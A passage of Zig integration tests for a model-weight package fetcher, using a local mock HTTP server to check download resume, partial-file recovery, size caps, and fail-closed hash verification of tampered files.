        \\            drop_at = STATE["drop_weight_at"] if allow_drop else None
        \\        if rng and rng.startswith("bytes="):
        \\            spec = rng[len("bytes="):].strip()
        \\            start_s, end_s = spec.split("-", 1)
        \\            start = int(start_s)
        \\            end = int(end_s) if end_s else (len(data) - 1)
        \\            if start >= len(data) or start > end:
        \\                with LOCK:
        \\                    STATE["log"].append({{"path": self.path, "range": rng, "status": 416}})
        \\                self.send_response(416)
        \\                self.send_header("Content-Range", f"bytes */{{len(data)}}")
        \\                self.send_header("Content-Length", "0")
        \\                self.end_headers()
        \\                return
        \\            chunk = data[start:end + 1]
        \\            with LOCK:
        \\                STATE["log"].append({{"path": self.path, "range": rng, "status": 206, "len": len(chunk)}})
        \\            self.send_response(206)
        \\            self.send_header("Accept-Ranges", "bytes")
        \\            self.send_header("Content-Range", f"bytes {{start}}-{{start + len(chunk) - 1}}/{{len(data)}}")
        \\            self.send_header("Content-Length", str(len(chunk)))
        \\            self.end_headers()
        \\            self.wfile.write(chunk)
        \\            return
        \\        if drop_at is not None:
        \\            with LOCK:
        \\                STATE["log"].append({{"path": self.path, "range": None, "status": 200, "dropped_at": drop_at}})
        \\            self.send_response(200)
        \\            self.send_header("Accept-Ranges", "bytes")
        \\            self.send_header("Content-Length", str(len(data)))
        \\            self.end_headers()
        \\            self.wfile.write(data[:drop_at])
        \\            self.wfile.flush()
        \\            self.close_connection = True
        \\            return
        \\        with LOCK:
        \\            STATE["log"].append({{"path": self.path, "range": None, "status": 200, "len": len(data)}})
        \\        self.send_response(200)
        \\        self.send_header("Accept-Ranges", "bytes")
        \\        self.send_header("Content-Length", str(len(data)))
        \\        self.end_headers()
        \\        self.wfile.write(data)
        \\    def do_GET(self):
        \\        p = self.path
        \\        if p == "/__log__":
        \\            with LOCK:
        \\                out = list(STATE["log"])
        \\            self._send_json(out)
        \\            return
        \\        if p == "/__reset__":
        \\            with LOCK:
        \\                STATE["drop_weight_at"] = None
        \\                STATE["fail_config_404"] = False
        \\                STATE["tamper_config"] = False
        \\                STATE["tamper_tok"] = False
        \\                STATE["log"].clear()
        \\            self._send_json({{"ok": True}})
        \\            return
        \\        if p.startswith("/__set__/"):
        \\            cmd = p[len("/__set__/"):]
        \\            with LOCK:
        \\                if cmd == "drop16k": STATE["drop_weight_at"] = 16384
        \\                elif cmd == "nodrop": STATE["drop_weight_at"] = None
        \\                elif cmd == "fail_cfg": STATE["fail_config_404"] = True
        \\                elif cmd == "ok_cfg": STATE["fail_config_404"] = False
        \\                elif cmd == "tamper_cfg": STATE["tamper_config"] = True
        \\                elif cmd == "tamper_tok": STATE["tamper_tok"] = True
        \\                elif cmd == "clear_log": STATE["log"].clear()
        \\            self._send_json({{"ok": True}})
        \\            return
        \\        if p == f"/api/models/org/oq4e/tree/{{COMMIT_MAIN}}?recursive=true":
        \\            self._send_json([
        \\                {{"type": "file", "path": "model.safetensors", "size": len(WEIGHT_BYTES), "lfs": {{"oid": WEIGHT_SHA, "size": len(WEIGHT_BYTES)}}}},
        \\                {{"type": "file", "path": "config.json", "size": len(CONFIG_BYTES)}},
        \\                {{"type": "file", "path": "unpinned_extra.bin", "size": len(UNWANTED_BYTES)}},
        \\            ])
        \\            return
        \\        if p == f"/org/oq4e/resolve/{{COMMIT_MAIN}}/model.safetensors":
        \\            self._serve_bytes(WEIGHT_BYTES, allow_drop=True)
        \\            return
        \\        if p == f"/org/oq4e/resolve/{{COMMIT_MAIN}}/config.json":
        \\            with LOCK:
        \\                fail404 = STATE["fail_config_404"]
        \\                tamper = STATE["tamper_config"]
        \\            if fail404:
        \\                self.send_response(404)
        \\                self.send_header("Content-Length", "0")
        \\                self.end_headers()
        \\                return
        \\            self._serve_bytes((b"TAMPERED" + CONFIG_BYTES[8:]) if tamper else CONFIG_BYTES)
        \\            return
        \\        if p == f"/org/oq4e/resolve/{{COMMIT_MAIN}}/unpinned_extra.bin":
        \\            self._serve_bytes(UNWANTED_BYTES)
        \\            return
        \\        if p == f"/org/hint4l/resolve/{{COMMIT_TOK}}/oversized.json":
        \\            self.send_response(200)
        \\            self.send_header("Content-Length", str(100 * 1024 * 1024))
        \\            self.end_headers()
        \\            return
        \\        if p in (
        \\            f"/org/hint4l/resolve/{{COMMIT_TOK}}/tokenizer.json",
        \\            f"/org/hint4l/resolve/{{COMMIT_TOK}}/nested/tok.json",
        \\        ):
        \\            with LOCK:
        \\                tamper = STATE["tamper_tok"]
        \\            self._serve_bytes((b"BAD" + TOK_BYTES[3:]) if tamper else TOK_BYTES)
        \\            return
        \\        self.send_response(404)
        \\        self.send_header("Content-Length", "0")
        \\        self.end_headers()
        \\
        \\srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f:
        \\    f.write(str(srv.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\srv.serve_forever()
        \\
    , .{
        commit_main,
        commit_tok,
        weight_sha,
        "{\"model_type\":\"qwen4_demo\",\"hidden_size\":1024}\\n",
        "{\"version\":\"1.0\",\"model\":{\"vocab\":{\"hello\":0,\"world\":1}}}\\n",
    });
    defer alloc.free(py_code);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = server_py, .data = py_code });

    var child = try std.process.spawn(io, .{
        .argv = &.{ "python3", server_py, port_file },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer child.kill(io);

    const port = try test_port.waitForPortFile(alloc, io, port_file);
    const base_url = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}", .{port});
    defer alloc.free(base_url);

    const httpGet = struct {
        fn run(a2: std.mem.Allocator, io2: std.Io, url: []const u8) ![]u8 {
            const res = try std.process.run(a2, io2, .{
                .argv = &.{ "curl", "-fsSL", "--noproxy", "127.0.0.1", url },
            });
            a2.free(res.stderr);
            return res.stdout;
        }
    }.run;

    const triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" };

    // Build a pinned manifest matching `org/oq4e` + extra `tokenizer.json` from `org/hint4l`.
    const good_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: hf-resume-test
        \\  version: 0.1.0
        \\weights:
        \\  oq4e:
        \\    source: hf://org/oq4e@{s}
        \\    optional: true
        \\    files:
        \\      model.safetensors: {s}
        \\      config.json: {s}
        \\      tokenizer.json:
        \\        source: hf://org/hint4l@{s}
        \\        sha256: {s}
        \\
    , .{ commit_main, weight_sha, config_sha, commit_tok, tok_sha });
    defer alloc.free(good_yaml);

    var m = try manifest.Manifest.parseFromYaml(alloc, good_yaml);
    defer m.deinit();
    const dep = &m.deps.items[0];

    // 1. `config.json` fails with 404 before `model.safetensors` is asked for, because weights come last.
    //    Second run completes the pack, downloading extra `tokenizer.json` beside weights and
    //    ignoring `unpinned_extra.bin`.
    {
        const store_a = try std.fmt.allocPrint(alloc, "{s}/store_a", .{root2});
        defer alloc.free(store_a);
        const u_rst_a = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst_a);
        alloc.free(try httpGet(alloc, io, u_rst_a));
        const u_fail = try std.fmt.allocPrint(alloc, "{s}/__set__/fail_cfg", .{base_url});
        defer alloc.free(u_fail);
        alloc.free(try httpGet(alloc, io, u_fail));

        try std.testing.expectError(
            fetcher.FetchError.Exited,
            fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
                .target_triple = triple,
                .store_root = store_a,
                .hf_api_base = base_url,
            }),
        );

        const u_log = try std.fmt.allocPrint(alloc, "{s}/__log__", .{base_url});
        defer alloc.free(u_log);
        const failed_log = try httpGet(alloc, io, u_log);
        defer alloc.free(failed_log);
        try std.testing.expect(std.mem.indexOf(u8, failed_log, "model.safetensors") == null);

        // Now allow `config.json` and clear request log.
        const u_ok = try std.fmt.allocPrint(alloc, "{s}/__set__/ok_cfg", .{base_url});
        defer alloc.free(u_ok);
        alloc.free(try httpGet(alloc, io, u_ok));
        const u_clr = try std.fmt.allocPrint(alloc, "{s}/__set__/clear_log", .{base_url});
        defer alloc.free(u_clr);
        alloc.free(try httpGet(alloc, io, u_clr));

        var le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_a,
            .hf_api_base = base_url,
        });
        defer le.deinit(alloc);

        const log_json = try httpGet(alloc, io, u_log);
        defer alloc.free(log_json);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "model.safetensors") != null);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "config.json") != null);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "tokenizer.json") != null);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "unpinned_extra.bin") == null);

        // Verify installed files: pinned + extra tokenizer.json present, unpinned file absent.
        const tok_dst = try std.fmt.allocPrint(alloc, "{s}/weights/oq4e/tokenizer.json", .{store_a});
        defer alloc.free(tok_dst);
        const tok_read = try std.Io.Dir.cwd().readFileAlloc(io, tok_dst, alloc, .limited(4096));
        defer alloc.free(tok_read);
        try std.testing.expectEqualStrings(tok_bytes, tok_read);

        const unwanted_dst = try std.fmt.allocPrint(alloc, "{s}/weights/oq4e/unpinned_extra.bin", .{store_a});
        defer alloc.free(unwanted_dst);
        try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, unwanted_dst, .{}));
    }

    // 2. Real mid-file byte-range resume (`curl -C -` sends `Range: bytes=16384-` -> `206 Partial Content`).
    //    With in-run transient retry (#1595 R1), a one-shot drop at 16384 bytes recovers inside
    //    the same `installDepWithOptions` call via Range resume.
    {
        const store_b = try std.fmt.allocPrint(alloc, "{s}/store_b", .{root2});
        defer alloc.free(store_b);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));
        const u_drop = try std.fmt.allocPrint(alloc, "{s}/__set__/drop16k", .{base_url});
        defer alloc.free(u_drop);
        alloc.free(try httpGet(alloc, io, u_drop));

        var le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_b,
            .hf_api_base = base_url,
        });
        defer le.deinit(alloc);

        const u_log = try std.fmt.allocPrint(alloc, "{s}/__log__", .{base_url});
        defer alloc.free(u_log);
        const log_json = try httpGet(alloc, io, u_log);
        defer alloc.free(log_json);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "\"dropped_at\": 16384") != null);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "\"range\": \"bytes=16384-\"") != null);
        try std.testing.expect(std.mem.indexOf(u8, log_json, "\"status\": 206") != null);

        const wt_dst = try std.fmt.allocPrint(alloc, "{s}/weights/oq4e/model.safetensors", .{store_b});
        defer alloc.free(wt_dst);
        const got_sha = try fetcher.sha256File(alloc, wt_dst);
        try std.testing.expectEqualStrings(&weight_sha, &got_sha);
    }

    // 3. Corrupted `.part` prefix & oversized `.part` (HTTP 416) reset cleanly and succeed.
    {
        const store_c = try std.fmt.allocPrint(alloc, "{s}/store_c", .{root2});
        defer alloc.free(store_c);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));
        const u_fail = try std.fmt.allocPrint(alloc, "{s}/__set__/fail_cfg", .{base_url});
        defer alloc.free(u_fail);
        alloc.free(try httpGet(alloc, io, u_fail));

        // Create the partial directory via an interrupted run, then corrupt `config.json.part`
        // with wrong prefix bytes AND corrupt `tokenizer.json.part` with oversized bytes (triggers 416).
        try std.testing.expectError(
            fetcher.FetchError.Exited,
            fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
                .target_triple = triple,
                .store_root = store_c,
                .hf_api_base = base_url,
            }),
        );
        const partial_root = try std.fmt.allocPrint(alloc, "{s}/.partial", .{store_c});
        defer alloc.free(partial_root);
        var pdir = try std.Io.Dir.cwd().openDir(io, partial_root, .{ .iterate = true });
        defer pdir.close(io);
        var it = pdir.iterate();
        var hf_sub_name: ?[]u8 = null;
        defer if (hf_sub_name) |s| alloc.free(s);
        while (try it.next(io)) |ent| {
            if (std.mem.startsWith(u8, ent.name, "hf-")) {
                hf_sub_name = try alloc.dupe(u8, ent.name);
                break;
            }
        }
        try std.testing.expect(hf_sub_name != null);
        const cfg_part_rel = fetcher.hfPartRelPath("config.json");
        const cfg_part = try std.fmt.allocPrint(alloc, "{s}/{s}/{s}", .{ partial_root, hf_sub_name.?, &cfg_part_rel });
        defer alloc.free(cfg_part);
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = cfg_part, .data = "CORRUPT!" });
        const tok_part_rel = fetcher.hfPartRelPath("tokenizer.json");
        const tok_part = try std.fmt.allocPrint(alloc, "{s}/{s}/{s}", .{ partial_root, hf_sub_name.?, &tok_part_rel });
        defer alloc.free(tok_part);
        try std.Io.Dir.cwd().writeFile(io, .{
            .sub_path = tok_part,
            .data = "OVERSIZED-CORRUPT-PART-TRIGGERING-HTTP-416-RANGE-NOT-SATISFIABLE-BYTES-PADDING-0123456789",
        });

        const u_ok = try std.fmt.allocPrint(alloc, "{s}/__set__/ok_cfg", .{base_url});
        defer alloc.free(u_ok);
        alloc.free(try httpGet(alloc, io, u_ok));

        var le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
            .target_triple = triple,
            .store_root = store_c,
            .hf_api_base = base_url,
        });
        defer le.deinit(alloc);
    }

    // 4. Tampered non-LFS pinned file AND tampered extra-repo file fail closed with `HashMismatch`.
    {
        const store_d = try std.fmt.allocPrint(alloc, "{s}/store_d", .{root2});
        defer alloc.free(store_d);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));
        const u_tc = try std.fmt.allocPrint(alloc, "{s}/__set__/tamper_cfg", .{base_url});
        defer alloc.free(u_tc);
        alloc.free(try httpGet(alloc, io, u_tc));

        try std.testing.expectError(
            fetcher.FetchError.HashMismatch,
            fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
                .target_triple = triple,
                .store_root = store_d,
                .hf_api_base = base_url,
            }),
        );

        const store_e = try std.fmt.allocPrint(alloc, "{s}/store_e", .{root2});
        defer alloc.free(store_e);
        alloc.free(try httpGet(alloc, io, u_rst));
        const u_tt = try std.fmt.allocPrint(alloc, "{s}/__set__/tamper_tok", .{base_url});
        defer alloc.free(u_tt);
        alloc.free(try httpGet(alloc, io, u_tt));

        try std.testing.expectError(
            fetcher.FetchError.HashMismatch,
            fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
                .target_triple = triple,
                .store_root = store_e,
                .hf_api_base = base_url,
            }),
        );
    }

    // 5. Missing pinned file in repo fails closed.
    {
        const missing_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: missing-pin-test
            \\  version: 0.1.0
            \\weights:
            \\  oq4e:
            \\    source: hf://org/oq4e@{s}
            \\    files:
            \\      does_not_exist.json: {s}
            \\
        , .{ commit_main, config_sha });
        defer alloc.free(missing_yaml);
        var m_miss = try manifest.Manifest.parseFromYaml(alloc, missing_yaml);
        defer m_miss.deinit();
        const store_f = try std.fmt.allocPrint(alloc, "{s}/store_f", .{root2});
        defer alloc.free(store_f);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));
        try std.testing.expectError(
            fetcher.FetchError.IoFailed,
            fetcher.installDepWithOptions(alloc, io, &m_miss.deps.items[0], "metal", .{
                .target_triple = triple,
                .store_root = store_f,
                .hf_api_base = base_url,
            }),
        );
    }

    // 6. Optional weight flow: default `installManifestDeps` downloads 0 weights;
    //    `install_weight = "oq4e"` downloads only the picked optional weight (including extra `tokenizer.json` with `path:`).
    {
        const opt_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: opt-weight-flow
            \\  version: 0.1.0
            \\weights:
            \\  oq4e:
            \\    source: hf://org/oq4e@{s}
            \\    optional: true
            \\    files:
            \\      model.safetensors: {s}
            \\      config.json: {s}
            \\      tokenizer.json:
            \\        source: hf://org/hint4l@{s}
            \\        sha256: {s}
            \\        path: nested/tok.json
            \\
        , .{ commit_main, weight_sha, config_sha, commit_tok, tok_sha });
        defer alloc.free(opt_yaml);
        var m_opt = try manifest.Manifest.parseFromYaml(alloc, opt_yaml);
        defer m_opt.deinit();

        const store_g = try std.fmt.allocPrint(alloc, "{s}/store_g", .{root2});
        defer alloc.free(store_g);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));

        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();

        // Default install: 0 weights downloaded.
        const n0 = try fetcher.installManifestDeps(alloc, io, &m_opt, &lf, &.{}, "metal", .{
            .target_triple = triple,
            .store_root = store_g,
            .hf_api_base = base_url,
            .allow_resolution = true,
        });
        try std.testing.expectEqual(@as(usize, 0), n0);
        const wt_path = try std.fmt.allocPrint(alloc, "{s}/weights/oq4e/model.safetensors", .{store_g});
        defer alloc.free(wt_path);
        try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, wt_path, .{}));

        // Explicit `--weight oq4e`: installs the pinned pack + renamed extra `nested/tok.json` -> `tokenizer.json`.
        const n1 = try fetcher.installManifestDeps(alloc, io, &m_opt, &lf, &.{"oq4e"}, "metal", .{
            .target_triple = triple,
            .store_root = store_g,
            .hf_api_base = base_url,
            .allow_resolution = true,
            .install_weight = .{
                .dep = &m_opt.deps.items[0],
                .requester_from = "root:opt-weight-flow",
            },
        });
        try std.testing.expectEqual(@as(usize, 1), n1);
        _ = try std.Io.Dir.cwd().statFile(io, wt_path, .{});
        const tok_dst = try std.fmt.allocPrint(alloc, "{s}/weights/oq4e/tokenizer.json", .{store_g});
        defer alloc.free(tok_dst);
        const tok_read = try std.Io.Dir.cwd().readFileAlloc(io, tok_dst, alloc, .limited(4096));
        defer alloc.free(tok_read);
        try std.testing.expectEqualStrings(tok_bytes, tok_read);
    }

    // 7. Extra-file size cap (`HF_EXTRA_FILE_MAX_BYTES` = 64 MiB): a 100 MiB response is refused
    //    immediately by curl `--max-filesize` before writing bytes to disk.
    {
        const cap_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: extra-cap-test
            \\  version: 0.1.0
            \\weights:
            \\  oq4e:
            \\    source: hf://org/oq4e@{s}
            \\    files:
            \\      config.json: {s}
            \\      tokenizer.json:
            \\        source: hf://org/hint4l@{s}
            \\        sha256: {s}
            \\        path: oversized.json
            \\
        , .{ commit_main, config_sha, commit_tok, tok_sha });
        defer alloc.free(cap_yaml);
        var m_cap = try manifest.Manifest.parseFromYaml(alloc, cap_yaml);
        defer m_cap.deinit();
        const store_h = try std.fmt.allocPrint(alloc, "{s}/store_h", .{root2});
        defer alloc.free(store_h);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));

        try std.testing.expectError(
            fetcher.FetchError.Exited,
            fetcher.installDepWithOptions(alloc, io, &m_cap.deps.items[0], "metal", .{
                .target_triple = triple,
                .store_root = store_h,
                .hf_api_base = base_url,
            }),
        );
    }

    // 8. Unpinned non-LFS file (list-form `files:`): never trusted on size match alone;
    //    stale same-size foreign bytes in `.partial` are overwritten by a fresh download.
    {
        const list_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: unpinned-nonlfs-test
            \\  version: 0.1.0
            \\weights:
            \\  oq4e:
            \\    source: hf://org/oq4e@{s}
            \\    files:
            \\      - config.json
            \\
        , .{commit_main});
        defer alloc.free(list_yaml);
        var m_list = try manifest.Manifest.parseFromYaml(alloc, list_yaml);
        defer m_list.deinit();
        const store_i = try std.fmt.allocPrint(alloc, "{s}/store_i", .{root2});
        defer alloc.free(store_i);
        const u_rst = try std.fmt.allocPrint(alloc, "{s}/__reset__", .{base_url});
        defer alloc.free(u_rst);
        alloc.free(try httpGet(alloc, io, u_rst));

        // First fail `config.json` to create the partial directory, then plant foreign bytes of
        // the EXACT same length as `config_bytes` into `config.json` inside `.partial/`.
        const u_fail = try std.fmt.allocPrint(alloc, "{s}/__set__/fail_cfg", .{base_url});
        defer alloc.free(u_fail);
        alloc.free(try httpGet(alloc, io, u_fail));
        try std.testing.expectError(
            fetcher.FetchError.Exited,
            fetcher.installDepWithOptions(alloc, io, &m_list.deps.items[0], "metal", .{
                .target_triple = triple,
                .store_root = store_i,
                .hf_api_base = base_url,
            }),
        );
        const partial_root = try std.fmt.allocPrint(alloc, "{s}/.partial", .{store_i});
        defer alloc.free(partial_root);
        var pdir = try std.Io.Dir.cwd().openDir(io, partial_root, .{ .iterate = true });
        defer pdir.close(io);
        var pit = pdir.iterate();
        var hf_sub: ?[]u8 = null;
        defer if (hf_sub) |s| alloc.free(s);
        while (try pit.next(io)) |ent| {
            if (std.mem.startsWith(u8, ent.name, "hf-")) {
                hf_sub = try alloc.dupe(u8, ent.name);
                break;
            }
        }
        try std.testing.expect(hf_sub != null);
        const foreign = try alloc.alloc(u8, config_bytes.len);
        defer alloc.free(foreign);
        @memset(foreign, 'X');
        const planted = try std.fmt.allocPrint(alloc, "{s}/{s}/tree/config.json", .{ partial_root, hf_sub.? });
        defer alloc.free(planted);
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = planted, .data = foreign });

        const u_ok = try std.fmt.allocPrint(alloc, "{s}/__set__/ok_cfg", .{base_url});
        defer alloc.free(u_ok);
        alloc.free(try httpGet(alloc, io, u_ok));

        var le = try fetcher.installDepWithOptions(alloc, io, &m_list.deps.items[0], "metal", .{
            .target_triple = triple,
            .store_root = store_i,
            .hf_api_base = base_url,
        });
        defer le.deinit(alloc);

        const cfg_dst = try std.fmt.allocPrint(alloc, "{s}/weights/oq4e/config.json", .{store_i});
        defer alloc.free(cfg_dst);
        const got_cfg = try std.Io.Dir.cwd().readFileAlloc(io, cfg_dst, alloc, .limited(4096));
        defer alloc.free(got_cfg);
        try std.testing.expectEqualStrings(config_bytes, got_cfg);
    }
}

test "quickpack.fetcher: transactional qpk install --weight resumes across deleted txn slots and cleans stale/abandoned partials" {
    const a = std.testing.allocator;
    const io = std.testing.io;
    const gc = @import("history.zig");
    const home_env_t = @import("home_env.zig");
    const resolution = @import("resolution.zig");

    const orig_cwd = try std.Io.Dir.cwd().realPathFileAlloc(io, ".", a);
    defer {
        fsopen.changeDirPath(a, orig_cwd) catch {};
        a.free(orig_cwd);
    }

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const tmp_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(tmp_abs);

    try tmp.dir.createDirPath(io, "proj");
    try tmp.dir.createDirPath(io, "home");
    const proj_abs = try std.fmt.allocPrint(a, "{s}/proj", .{tmp_abs});
    defer a.free(proj_abs);
    const home_abs = try std.fmt.allocPrint(a, "{s}/home", .{tmp_abs});
    defer a.free(home_abs);
    const home_env = home_env_t.HomeEnv{ .quickpack_home = home_abs, .home = home_abs };

    const commit_main = "cccccccccccccccccccccccccccccccccccccccc";
    const commit_tok = "dddddddddddddddddddddddddddddddddddddddd";

    var shard_a: [65536]u8 = undefined;
    std.mem.writeInt(u64, shard_a[0..8], 2, .little);
    shard_a[8] = '{';
    shard_a[9] = '}';
    for (shard_a[10..], 10..) |*b, i| b.* = @truncate((i * 17 + 3) & 0xff);
    var shard_a_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(&shard_a, &shard_a_raw, .{});
    const shard_a_sha = std.fmt.bytesToHex(shard_a_raw, .lower);

    var shard_b: [65536]u8 = undefined;
    std.mem.writeInt(u64, shard_b[0..8], 2, .little);
    shard_b[8] = '{';
    shard_b[9] = '}';
    for (shard_b[10..], 10..) |*b, i| b.* = @truncate((i * 29 + 11) & 0xff);
    var shard_b_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(&shard_b, &shard_b_raw, .{});
    const shard_b_sha = std.fmt.bytesToHex(shard_b_raw, .lower);

    const tok_bytes = "{\"version\":\"1.0\",\"model\":{\"vocab\":{\"ok\":0}}}\n";
    var tok_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(tok_bytes, &tok_raw, .{});
    const tok_sha = std.fmt.bytesToHex(tok_raw, .lower);

    const port_file = try std.fmt.allocPrint(a, "{s}/port.txt", .{tmp_abs});
    defer a.free(port_file);
    const server_py = try std.fmt.allocPrint(a, "{s}/txn_hf_srv.py", .{tmp_abs});
    defer a.free(server_py);

    const py_code = try std.fmt.allocPrint(a,
        \\import http.server, json, os, sys, threading
        \\
        \\COMMIT_MAIN = "{s}"
        \\COMMIT_TOK = "{s}"
        \\SHARD_A = (2).to_bytes(8, "little") + b"{{}}" + bytes((i * 17 + 3) & 0xff for i in range(10, 65536))
        \\SHARD_B = (2).to_bytes(8, "little") + b"{{}}" + bytes((i * 29 + 11) & 0xff for i in range(10, 65536))
        \\SHARD_A_SHA = "{s}"
        \\SHARD_B_SHA = "{s}"
        \\TOK_BYTES = b'{s}'
        \\STATE = {{"drop_b_at": 16384, "log": []}}
        \\LOCK = threading.Lock()
        \\
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    protocol_version = "HTTP/1.1"
        \\    def log_message(self, *args): pass
        \\    def _send_json(self, obj, code=200):
        \\        body = json.dumps(obj).encode()
        \\        self.send_response(code)
        \\        self.send_header("Content-Type", "application/json")
        \\        self.send_header("Content-Length", str(len(body)))
        \\        self.end_headers()
        \\        self.wfile.write(body)
        \\    def _serve_bytes(self, data, drop_at=None):
        \\        rng = self.headers.get("Range")
        \\        if rng and rng.startswith("bytes="):
        \\            if drop_at is not None:
        \\                with LOCK:
        \\                    STATE["log"].append({{"path": self.path, "range": rng, "status": 503}})
        \\                self.send_response(503)
        \\                self.send_header("Content-Length", "0")
        \\                self.end_headers()
        \\                return
        \\            start_s, end_s = rng[6:].strip().split("-", 1)
        \\            start = int(start_s)
        \\            end = int(end_s) if end_s else (len(data) - 1)
        \\            chunk = data[start:end + 1]
        \\            with LOCK:
        \\                STATE["log"].append({{"path": self.path, "range": rng, "status": 206, "len": len(chunk)}})
        \\            self.send_response(206)
        \\            self.send_header("Accept-Ranges", "bytes")
        \\            self.send_header("Content-Range", f"bytes {{start}}-{{start + len(chunk) - 1}}/{{len(data)}}")
        \\            self.send_header("Content-Length", str(len(chunk)))
        \\            self.end_headers()
        \\            self.wfile.write(chunk)
        \\            return
        \\        if drop_at is not None:
        \\            with LOCK:
        \\                STATE["log"].append({{"path": self.path, "range": None, "status": 200, "dropped_at": drop_at}})
        \\            self.send_response(200)
        \\            self.send_header("Accept-Ranges", "bytes")
        \\            self.send_header("Content-Length", str(len(data)))
        \\            self.end_headers()
        \\            self.wfile.write(data[:drop_at])
        \\            self.wfile.flush()
        \\            self.close_connection = True
        \\            return
        \\        with LOCK:
        \\            STATE["log"].append({{"path": self.path, "range": None, "status": 200, "len": len(data)}})
        \\        self.send_response(200)
        \\        self.send_header("Accept-Ranges", "bytes")
        \\        self.send_header("Content-Length", str(len(data)))
        \\        self.end_headers()
        \\        self.wfile.write(data)
        \\    def do_GET(self):
        \\        p = self.path
        \\        if p == "/__log__":
        \\            with LOCK: out = list(STATE["log"])
        \\            self._send_json(out)
        \\            return
        \\        if p == "/__allow_complete__":
        \\            with LOCK:
        \\                STATE["drop_b_at"] = None
        \\                STATE["log"].clear()
        \\            self._send_json({{"ok": True}})
        \\            return
        \\        if p == f"/api/models/org/oq4e/tree/{{COMMIT_MAIN}}?recursive=true":
        \\            self._send_json([
        \\                {{"type": "file", "path": "shard_a.safetensors", "size": len(SHARD_A), "lfs": {{"oid": SHARD_A_SHA, "size": len(SHARD_A)}}}},
        \\                {{"type": "file", "path": "shard_b.safetensors", "size": len(SHARD_B), "lfs": {{"oid": SHARD_B_SHA, "size": len(SHARD_B)}}}},
        \\            ])
        \\            return
        \\        if p == f"/org/oq4e/resolve/{{COMMIT_MAIN}}/shard_a.safetensors":
        \\            self._serve_bytes(SHARD_A)
        \\            return
        \\        if p == f"/org/oq4e/resolve/{{COMMIT_MAIN}}/shard_b.safetensors":
        \\            with LOCK: d = STATE["drop_b_at"]
        \\            self._serve_bytes(SHARD_B, drop_at=d)
        \\            return
        \\        if p == f"/org/hint4l/resolve/{{COMMIT_TOK}}/tokenizer.json":
        \\            self._serve_bytes(TOK_BYTES)
        \\            return
        \\        self.send_response(404)
        \\        self.send_header("Content-Length", "0")
        \\        self.end_headers()
        \\
        \\srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f:
        \\    f.write(str(srv.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\srv.serve_forever()
        \\
    , .{
        commit_main,
        commit_tok,
        shard_a_sha,
        shard_b_sha,
        "{\"version\":\"1.0\",\"model\":{\"vocab\":{\"ok\":0}}}\\n",
    });
    defer a.free(py_code);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = server_py, .data = py_code });

    var child = try std.process.spawn(io, .{
        .argv = &.{ "python3", server_py, port_file },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer child.kill(io);

    const port = try test_port.waitForPortFile(a, io, port_file);
    const base_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}", .{port});
    defer a.free(base_url);

    const httpGet = struct {
        fn run(al: std.mem.Allocator, io2: std.Io, url: []const u8) ![]u8 {
            const res = try std.process.run(al, io2, .{
                .argv = &.{ "curl", "-fsSL", "--noproxy", "127.0.0.1", url },
            });
            al.free(res.stderr);
